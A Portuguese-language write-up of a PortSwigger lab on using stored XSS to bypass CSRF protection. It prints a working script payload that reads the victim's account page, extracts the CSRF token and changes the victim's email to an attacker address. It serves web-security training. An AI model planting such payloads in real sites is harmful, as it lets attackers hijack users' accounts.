# Lab 16 — Exploiting XSS to perform CSRF

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-perform-csrf  
**Categoria:** XSS

## Objetivo
Usar XSS para realizar CSRF e alterar o endereço de email da vítima.

## Vulnerabilidade
Stored XSS nos comentários do blog. Existe proteção CSRF no formulário de alteração de email, mas o XSS permite que JavaScript execute no contexto da sessão da vítima. Isso possibilita ler a página `/my-account` da vítima, extrair o token CSRF presente no formulário, e usá-lo para fazer uma requisição autenticada alterando o email.

## Passos para resolver
1. Submeta um comentário com o payload abaixo em qualquer post do blog
2. Aguarde o bot visualizar o comentário
3. O script é executado no contexto da sessão da vítima
4. O script lê a página `/my-account` da vítima, extrai o token CSRF com regex
5. Usa o token para alterar o email da vítima

## Payload
```javascript
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get', '/my-account', true);
req.send();

function handleResponse() {
  var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
  var changeReq = new XMLHttpRequest();
  changeReq.open('post', '/my-account/change-email', true);
  changeReq.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
  changeReq.send('csrf=' + token + '&email=atacante@evil.com');
}
</script>
```

## Por que funciona
O XSS essencialmente anula proteções CSRF. O script executa com a identidade da vítima (mesma origem, mesmo cookie de sessão). Isso permite fazer requisições autenticadas para qualquer endpoint da aplicação e ler as respostas. O token CSRF — que deveria ser segredo do usuário — é lido diretamente do HTML da página `/my-account` via regex. Com o token em mãos, a requisição de alteração de email passa na validação CSRF como se fosse legítima.
